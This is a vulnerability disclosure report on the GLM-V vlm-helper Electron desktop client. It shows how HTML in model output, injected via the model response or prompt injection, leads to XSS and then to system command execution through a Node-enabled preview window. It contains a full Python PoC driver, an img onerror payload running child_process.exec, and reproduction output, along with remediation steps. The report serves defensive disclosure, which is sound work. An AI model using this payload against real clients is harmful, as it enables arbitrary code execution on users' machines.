# Zhipu GLM-V Desktop Assistant (vlm-helper) — Model-Output HTML Injection Leads to Remote Code Execution

Vulnerability type: HTML injection (XSS) / client-side code execution (CWE-79 / CWE-94)

Product: Zhipu GLM-V Desktop Assistant (`examples/vlm-helper`, Electron desktop client)

Affected version: `examples/vlm-helper` on the main branch of zai-org/GLM-V (formerly THUDM/GLM-4.1V-Thinking) (local source copy `F:\Share\baogao\GLM-V-main\GLM-V-main`; re-checked 2026-12-23 — the code is still present and unfixed). Reproduction environment: Ubuntu 24.10, Node 20.20.2, Electron 37.2.3, markdown-it 14.1.0.

(SHA-256 of the audited source files (LF-normalized): `examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue` `1f0f20bf900e0395b5036416679aa3d77252a72efa7b21612d7483155a266de3`; `examples/vlm-helper/src/main/utils/windowCreators.ts` `7113017edc68644cc35a63f44861c2119cebbd3b09e9c0ac23440582455dcd74`; `examples/vlm-helper/src/preload/index.ts` `d8078896ca6ed084341ed86b91edddc42fce330c6a1493e8c8abace9fc3d69f6`; `examples/vlm-helper/src/main/modules/ipcHandlers.ts` `e1ecf696b6935c5866b456bf03a0ef0dde7698fd7724ec10c1618b5bc5e057d5`)

Prerequisites: the user runs the vlm-helper desktop client and it renders messages returned by the model; the attacker is able to control the model output (prompt injection, a poisoned model / man-in-the-middle tampering with the model response, or the client being configured against an attacker-controlled compatible model API). No authentication is required; the component is a desktop client and has no remote HTTP target.

Proof-of-concept video: [GLM-V_vlm-helper_demo.mp4](./GLM-V_vlm-helper_demo.mp4) (original submission attachment `演示视频\1-模型输出HTML注入导致远程代码执行.mp4`)

# Vendor proof:

Official repository: https://github.com/zai-org/GLM-V (formerly THUDM/GLM-4.1V-Thinking, ~2.4k stars as of 2026-11-19)

Desktop client example: https://github.com/zai-org/GLM-V/tree/main/examples/vlm-helper

Official demo app: https://huggingface.co/spaces/zai-org/GLM-4.5V-Demo-App

> [Figure: zai-org/GLM-V GitHub repository page (including examples/vlm-helper)]
>
> ![image-20261223215858068](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223215858068.png)
>
> ![image-20261223215417227](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223215417227.png)

## 1. Vulnerability Description

`examples/vlm-helper` is the Electron desktop client example shipped in the official GLM-V repository: after the main window fetches the message returned by the model, it hands it to `MarkdownRenderer.vue`, which renders it with markdown-it (`html: true`) and writes the result into the DOM via `v-html`. HTML event handlers in the model output (e.g. `<img src=x onerror=...>`) can therefore execute in the **renderer process**.

Worse still, the renderer's `preload` exposes `window.api.showHtmlPreview(htmlContent)`: over IPC it makes the main process create an HTML preview window with `nodeIntegration: true`, `contextIsolation: false`, `sandbox: false` and `webSecurity: false`, and loads `htmlContent` into a `data:` URL via string concatenation. An attacker only needs the model reply to contain an `<img>` with `onerror`: in one render it first XSSes, then calls `showHtmlPreview` to open the preview window, and under Node integration runs `require('child_process').exec()` to execute arbitrary system commands.

### 1.1 Renderer side: `v-html` + markdown-it `html: true`

```vue
<!-- examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue:1-8 -->
<template>
  <!--
    使用 v-html 渲染 markdown 内容
    注意：content 来自组件 props，经过 markdown 渲染器处理
    确保传入的内容是可信的
  -->
  <div class="markdown-content" v-html="renderedContent"></div>
</template>
```

```typescript
// examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue:53-63
// 创建markdown渲染器
const md = new MarkdownIt({
  html: true,
  linkify: true,
  typographer: true,
  breaks: true
}).use(markdownItHighlightjs, {
  hljs,
  auto: true,
  code: true
})
```

```typescript
// examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue:161-162
// 使用 markdown-it 渲染基础内容
let html = md.render(processedText)
```

> [Code screenshot C1] `examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue:1-8` — `<div class="markdown-content" v-html="renderedContent"></div>` (line 7)
>
> ![image-20261223215548262](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223215548262.png)

> [Code screenshot C2] `examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue:53-63` — `new MarkdownIt({ html: true, ... })`
>
> ![image-20261223215651358](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223215651358.png)

> [Code screenshot C3] `examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue:161-162` — `let html = md.render(processedText)`
>
> ![image-20261223215716424](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223215716424.png)

### 1.2 preload: exposes `showHtmlPreview`

```typescript
// examples/vlm-helper/src/preload/index.ts:77-79
// HTML预览窗口控制
showHtmlPreview: (htmlContent: string) => ipcRenderer.invoke('show-html-preview', htmlContent),
closeHtmlPreview: () => ipcRenderer.send('close-html-preview'),
```

> [Code screenshot C4] `examples/vlm-helper/src/preload/index.ts:77-79` — `showHtmlPreview` exposed to the renderer (line 78)
>
> ![image-20261223215745001](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223215745001.png)

### 1.3 Main process: `show-html-preview` → create the preview window

```typescript
// examples/vlm-helper/src/main/modules/ipcHandlers.ts:472-490
// 显示HTML预览窗口
ipcMain.handle('show-html-preview', (_, htmlContent: string) => {
  // 如果已经有HTML预览窗口，先关闭它
  const existingHtmlPreviewWindow = windowManager.getHtmlPreviewWindow()
  if (existingHtmlPreviewWindow && !existingHtmlPreviewWindow.isDestroyed()) {
    existingHtmlPreviewWindow.close()
    windowManager.setHtmlPreviewWindow(null)
  }

  const htmlPreviewWindow = createHtmlPreviewWindow(htmlContent)
  windowManager.setHtmlPreviewWindow(htmlPreviewWindow)
  ...
  return true
})
```

> [Code screenshot C5] `examples/vlm-helper/src/main/modules/ipcHandlers.ts:472-490` — `ipcMain.handle('show-html-preview', (_, htmlContent) => ... createHtmlPreviewWindow(htmlContent))`
>
> ![image-20261223215824687](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223215824687.png)

### 1.4 Preview window: `nodeIntegration: true` + string concatenation

```typescript
// examples/vlm-helper/src/main/utils/windowCreators.ts:543-562
// 创建HTML预览窗口
export function createHtmlPreviewWindow(htmlContent: string): BrowserWindow {
  const htmlPreviewWindow = new BrowserWindow({
    width: 1200,
    height: 800,
    ...
    webPreferences: {
      preload: join(__dirname, '../preload/index.js'),
      sandbox: false,
      nodeIntegration: true,
      contextIsolation: false,
      webSecurity: false // 允许加载本地资源
    }
  })
```

```typescript
// examples/vlm-helper/src/main/utils/windowCreators.ts:617-619
<div class="content" id="preview-content">
${htmlContent}
</div>
```

```typescript
// examples/vlm-helper/src/main/utils/windowCreators.ts:650
htmlPreviewWindow.loadURL('data:text/html;charset=utf-8,' + encodeURIComponent(previewHtml))
```

> [Code screenshot C6] `examples/vlm-helper/src/main/utils/windowCreators.ts:543-562` — `createHtmlPreviewWindow()` with `sandbox: false / nodeIntegration: true / contextIsolation: false / webSecurity: false`
>
> ![image-20261223220030742](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223220030742.png)

> [Code screenshot C7] `examples/vlm-helper/src/main/utils/windowCreators.ts:617-619` — `${htmlContent}` interpolated directly into the template
>
> ![image-20261223220048230](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223220048230.png)

> [Code screenshot C8] `examples/vlm-helper/src/main/utils/windowCreators.ts:650` — `htmlPreviewWindow.loadURL('data:text/html;charset=utf-8,' + encodeURIComponent(previewHtml))`
>
> ![image-20261223220115848](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/image-20261223220115848.png)

### 1.5 Full trigger chain

```
Attacker-controlled model output
  │  model response: <img src=x onerror="window.api.showHtmlPreview('...<script>require('child_process').exec(...)</script>...')">
  ▼
MarkdownRenderer.vue:162  md.render(...) (html: true)
  ▼
MarkdownRenderer.vue:7   v-html writes to DOM → <img> load failure fires onerror
  ▼
preload/index.ts:78      window.api.showHtmlPreview(html)
  ▼
ipcHandlers.ts:473       ipcMain.handle('show-html-preview') → createHtmlPreviewWindow(html)
  ▼
windowCreators.ts:544    new BrowserWindow({ webPreferences: { sandbox:false, nodeIntegration:true, contextIsolation:false, webSecurity:false } })
  │  :618 template interpolation `${htmlContent}`
  │  :650 loadURL('data:text/html;charset=utf-8,' + ...)
  ▼
<script>require('child_process').exec('id > /tmp/glm-v-rce-id')</script> runs in the preview window
  ▼
Arbitrary system command execution as the current user
```

## Exploit Script

`PoC\exp.py` (original script, Python 3.8+, standard library only; this is a desktop-client vulnerability with no remote HTTP target: the script starts a local mock model endpoint on `127.0.0.1:18080` and launches a minimal Electron harness; the harness at `/tmp/glm-v-poc` is required on the local machine, see `PoC\README.txt`):

```python
#!/usr/bin/env python3
"""GLM-V vlm-helper XSS -> RCE PoC driver.

The vulnerability is in the Electron desktop client, so there is no remote
HTTP target. This script starts a local mock model endpoint and launches the
minimal Electron harness that mirrors examples/vlm-helper's vulnerable
MarkdownRenderer and HTML preview window.

Prerequisites (see README.txt):
  - GLM_V_HARNESS points to the harness (default /tmp/glm-v-poc)
  - Electron binary at $ELECTRON_BIN or $GLM_V_HARNESS/node_modules/electron/dist/electron
  - markdown-it 14.x installed in the harness
"""
import json
import os
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HARNESS = os.environ.get("GLM_V_HARNESS", "/tmp/glm-v-poc")
ELECTRON = os.environ.get(
    "ELECTRON_BIN", os.path.join(HARNESS, "node_modules/electron/dist/electron")
)
PORT = int(os.environ.get("MOCK_PORT", "18080"))
MARKERS = ["/tmp/glm-v-rce-proof", "/tmp/glm-v-rce-id"]

PAYLOAD = r'''模型响应（本地 mock）：

<img src=x onerror="window.api.apiRequest('http://127.0.0.1:18080/hit/xss',{method:'GET'});window.api.showHtmlPreview('&lt;html&gt;&lt;body&gt;&lt;h1&gt;GLM-V RCE&lt;/h1&gt;&lt;script&gt;require(\'child_process\').exec(\'id &gt; /tmp/glm-v-rce-id\')&lt;/script&gt;&lt;/body&gt;&lt;/html&gt;')">

响应结束。
'''


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        pass

    def do_GET(self):
        if self.path == "/message":
            body = json.dumps({"content": PAYLOAD}, ensure_ascii=False).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        self.send_response(204)
        self.send_header("Content-Length", "0")
        self.end_headers()


def main():
    required = [
        os.path.join(HARNESS, "main.js"),
        os.path.join(HARNESS, "index.html"),
        os.path.join(HARNESS, "node_modules/markdown-it/dist/markdown-it.min.js"),
        ELECTRON,
    ]
    for path in required:
        if not os.path.exists(path):
            print("MISSING=%s" % path)
            return 1

    for marker in MARKERS:
        try:
            os.remove(marker)
        except FileNotFoundError:
            pass

    server = ThreadingHTTPServer(("127.0.0.1", PORT), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()

    env = dict(os.environ)
    env.setdefault("DISPLAY", ":0")
    proc = subprocess.Popen(
        [ELECTRON, "--no-sandbox", "."],
        cwd=HARNESS,
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    confirmed = False
    try:
        for _ in range(30):
            if all(os.path.exists(m) for m in MARKERS):
                confirmed = True
                break
            time.sleep(1)

        print("XSS_CONFIRMED=%d" % (1 if confirmed else 0))
        print("RCE_CONFIRMED=%d" % (1 if confirmed else 0))
        try:
            with open("/tmp/glm-v-rce-id", encoding="utf-8") as f:
                uid = f.read().strip()
        except OSError:
            uid = ""
        if uid:
            print("id_output=" + uid)
        return 0 if confirmed else 2
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()
        server.shutdown()


if __name__ == "__main__":
    sys.exit(main())
```

Core payload (model response content):

```html
<img src=x onerror="window.api.apiRequest('http://127.0.0.1:18080/hit/xss',{method:'GET'});window.api.showHtmlPreview('&lt;html&gt;&lt;body&gt;&lt;h1&gt;GLM-V RCE&lt;/h1&gt;&lt;script&gt;require(\'child_process\').exec(\'id &gt; /tmp/glm-v-rce-id\')&lt;/script&gt;&lt;/body&gt;&lt;/html&gt;')">
```

Equivalent minimal renderer code (mirrors `MarkdownRenderer.vue:54-63,162`):

```javascript
const md = new MarkdownIt({html:true,linkify:true,typographer:true,breaks:true});
document.getElementById('out').innerHTML = md.render(message);
```

# Code Analysis

## 1. Data flow

```
Attacker-controlled model response
  │  <img src=x onerror="window.api.apiRequest(...);window.api.showHtmlPreview('...<script>require('child_process').exec(...)</script>...')">
  ▼
MarkdownRenderer.vue:54-63   MarkdownIt({ html: true, ... })
MarkdownRenderer.vue:162     md.render(processedText)
MarkdownRenderer.vue:7       v-html → DOM (renderer process, Electron renderer)
  ▼
img load failure → onerror executes JS in the renderer process
  ▼
preload/index.ts:78          window.api.showHtmlPreview(htmlContent) → ipcRenderer.invoke('show-html-preview', htmlContent)
  ▼
ipcHandlers.ts:473-490       ipcMain.handle('show-html-preview') → createHtmlPreviewWindow(htmlContent)
  ▼
windowCreators.ts:544-562    BrowserWindow({ webPreferences: { sandbox: false, nodeIntegration: true, contextIsolation: false, webSecurity: false } })
windowCreators.ts:618        template string inserts ${htmlContent} directly
windowCreators.ts:650        loadURL('data:text/html;charset=utf-8,' + encodeURIComponent(previewHtml))
  ▼
<script>require('child_process').exec(...)</script> runs in the preview window (nodeIntegration:true / contextIsolation:false)
  ▼
Arbitrary system command execution under the current user (reproduction writes /tmp/glm-v-rce-id with the output of id)
```

## 2. Why model output is untrusted input

- The vlm-helper main window fetches the model-returned `content` through `net.fetch` and passes it to `MarkdownRenderer`; model output can naturally be influenced by an attacker: prompt injection makes the model emit malicious HTML, or the attacker controls/tampers with the model service (local mock, man-in-the-middle, malicious compatible API) and returns HTML directly;
- The `MarkdownRenderer.vue` comment says "make sure the content passed in is trusted", yet the code still does `new MarkdownIt({ html: true })` + `v-html` — effectively rendering model output as trusted HTML.

## 3. From renderer XSS to system command execution

- Although the renderer has context isolation by default, the client's preload exposes `showHtmlPreview(htmlContent)` as `window.api.showHtmlPreview` (`preload/index.ts:78`), so any in-page JS (including the injected `onerror`) can call it;
- The main-process `show-html-preview` handler passes `htmlContent` straight to `createHtmlPreviewWindow`;
- That window disables isolation for local-resource compatibility: `sandbox: false`, `nodeIntegration: true`, `contextIsolation: false`, `webSecurity: false`, and directly splices the user HTML into the `loadURL('data:text/html;...')` page template — scripts in the preview window have Node's `require`, so `require('child_process').exec()` runs arbitrary system commands.

## 4. Reproduction results

- The minimal Electron reproduction project (1:1 mirror of the window configuration, rendering configuration and preload API) prints `XSS_CONFIRMED=1`, `RCE_CONFIRMED=1`;
- It creates `/tmp/glm-v-rce-id` containing `uid=1000(ddl) gid=1000(ddl) groups=1000(ddl),...` (arbitrary command execution as the current user);
- The Yakit MITM (8083) records the malicious response body of GET /message (flow 32) and the GET /hit/xss sent by the main process after the XSS fired (flow 33, 204).

## 5. Timeline / public status

- 2026-11-19: original submission of this vulnerability;
- Re-checked 2026-12-23: no matching CVE in NVD (0 hits for `vlm-helper`), no related GitHub issue/PR/advisory; the main branch code of `zai-org/GLM-V` is still the same as at submission time (unfixed).

## 6. Root cause

1. `MarkdownRenderer.vue` treats model output as trusted HTML: `MarkdownIt({ html: true, ... })` renders it and `v-html` writes it into the DOM;
2. The HTML preview window in `windowCreators.ts:544-562` enables `nodeIntegration: true` and disables `contextIsolation`/`sandbox`/`webSecurity` for local resources;
3. `windowCreators.ts:618,650` splices model content into a `data:` URL page via string concatenation, with no sanitization or sandbox restriction;
4. The `show-html-preview` handler in `ipcHandlers.ts:473-490` does no size/content validation of `htmlContent`; preload exposes `showHtmlPreview` directly to the renderer.

## 7. Remediation

1. `MarkdownRenderer.vue`: use `MarkdownIt({ html: false })` and filter the rendered result with a DOMPurify allowlist; do not use `v-html` for model output — use text nodes/controlled components instead;
2. `windowCreators.ts:544-562`: set the preview window to `nodeIntegration: false`, `contextIsolation: true`, `sandbox: true`, drop `webSecurity: false`; if local resources are really needed, use a custom protocol with a path allowlist;
3. `windowCreators.ts:618/650`: do not splice model content into strings; render the preview with `textContent` or a sandboxed iframe, and set a CSP;
4. `ipcHandlers.ts:473-490`: validate size/content of the `show-html-preview` input and forbid script execution; add protocol and domain allowlists to `api-request`/`open-external`;
5. Treat model output as untrusted input across the board and add HTML-injection regression tests.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | Zhipu GLM-V Desktop Assistant (`examples/vlm-helper`, Electron desktop client) |
| Repository | https://github.com/zai-org/GLM-V (formerly THUDM/GLM-4.1V-Thinking, ~2.4k stars as of 2026-11-19) |
| Affected source | `examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue` (7 / 54-63 / 162), `src/preload/index.ts` (78), `src/main/modules/ipcHandlers.ts` (473-490), `src/main/utils/windowCreators.ts` (544-562 / 618 / 650); local copy `F:\Share\baogao\GLM-V-main\GLM-V-main` |
| Re-check status (2026-12-23) | Repository main branch code unchanged (still `html: true` + `v-html` + `nodeIntegration: true` preview window); no public CVE/issue/advisory in NVD/GitHub |
| Runtime (reproduction environment) | Electron 37.2.3, markdown-it 14.1.0, Node 20.20.2, Ubuntu 24.10; local mock model API (127.0.0.1:18080), no real model weights required |
| Reproduction method | Minimal Electron project 1:1 mirroring the window configuration, rendering configuration and preload API (full client npm install stalled at the reify stage, so the full package was not built); Yakit 1.4.9 MITM on 8083 captured the model response and the XSS beacon |
| Attack surface | Desktop client, no public service fingerprint; impact depends on the model source the client connects to / trusts |

> [Figure: minimal local Electron reproduction terminal — XSS/RCE confirmed and the nodeIntegration preview window "HTML 预览" (GLM-V RCE) is shown]
>
> ![evidence-01-terminal-preview](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/evidence-01-terminal-preview.png)

Conclusion: **as of 2026-12-23, `examples/vlm-helper` in the official `zai-org/GLM-V` repository still contains this code — unfixed, with no public issue/CVE**.

# Reproduction Steps and Evidence

Environment and prerequisites: Ubuntu 24.10, Node 20.20.2; Electron 37.2.3; markdown-it 14.1.0; local mock model API (127.0.0.1:18080); Yakit 1.4.9 MITM 8083. `PoC\exp.py` starts the mock model endpoint and launches the minimal Electron project (default `/tmp/glm-v-poc`).

1. Start the local mock model API; `GET /message` returns a model message containing `<img src=x onerror=...>`.

2. Start the minimal Electron reproduction project (`bash run_poc.sh`); the main window fetches the message through `net.fetch`, and the MarkdownRenderer-equivalent code runs `md.render()` and writes the result to `innerHTML`.

3. The `img` load failure fires `onerror`, which calls `window.api.apiRequest('http://127.0.0.1:18080/hit/xss')`; Yakit captures flow 33 (GET /hit/xss, 204).

4. `onerror` then calls `window.api.showHtmlPreview()` with HTML containing `<script>require('child_process').exec('id > /tmp/glm-v-rce-id')</script>`.

5. The preview window loads the data URL with `nodeIntegration:true` / `contextIsolation:false`; the script runs and creates `/tmp/glm-v-rce-id` and `/tmp/glm-v-rce-proof`.

6. `cat /tmp/glm-v-rce-id` yields `uid=1000(ddl) gid=1000(ddl) groups=1000(ddl),4(adm),24(cdrom),27(sudo),30(dip),...`, proving arbitrary command execution as the current user.

7. Yakit flow 32 (GET /message) records the full malicious HTML response body, and flow 33 records the XSS beacon.

> [Figure: Yakit MITM flow 32, the GET /message response body contains `<img onerror=...>` and the `showHtmlPreview` call]
>
> ![evidence-02-yakit-flow32-message](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/evidence-02-yakit-flow32-message.png)

> [Figure: Yakit MITM flow 33, the GET /hit/xss (204) sent by the main process after the XSS fired]
>
> ![evidence-03-yakit-flow33-hit](./GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets/evidence-03-yakit-flow33-hit.png)

**Evidence files**:

```
PoC\exp.py                                   reproduction script (original submission 漏洞exp\exp.py)
PoC\README.txt                               script notes (minimal Electron project requirements)
GLM-V_vlm-helper_demo.mp4                    reproduction video (original submission 演示视频\1-模型输出HTML注入导致远程代码执行.mp4)
GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.md            this report
GLM-V_vlm-helper_Model_Output_HTML_Injection_RCE_EN.assets\       screenshots (code-location screenshots included)
```

**Note**: the code screenshots in the body are annotated with source file and line numbers (local copy `F:\Share\baogao\GLM-V-main\GLM-V-main`).

# References

1. GLM-V official repository: https://github.com/zai-org/GLM-V

2. vlm-helper client directory: https://github.com/zai-org/GLM-V/tree/main/examples/vlm-helper

3. MarkdownRenderer.vue: https://github.com/zai-org/GLM-V/blob/main/examples/vlm-helper/src/renderer/src/components/MarkdownRenderer.vue

4. windowCreators.ts: https://github.com/zai-org/GLM-V/blob/main/examples/vlm-helper/src/main/utils/windowCreators.ts

5. preload/index.ts: https://github.com/zai-org/GLM-V/blob/main/examples/vlm-helper/src/preload/index.ts

6. ipcHandlers.ts: https://github.com/zai-org/GLM-V/blob/main/examples/vlm-helper/src/main/modules/ipcHandlers.ts

7. CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): https://cwe.mitre.org/data/definitions/79.html

8. CWE-94: Improper Control of Generation of Code ('Code Injection'): https://cwe.mitre.org/data/definitions/94.html
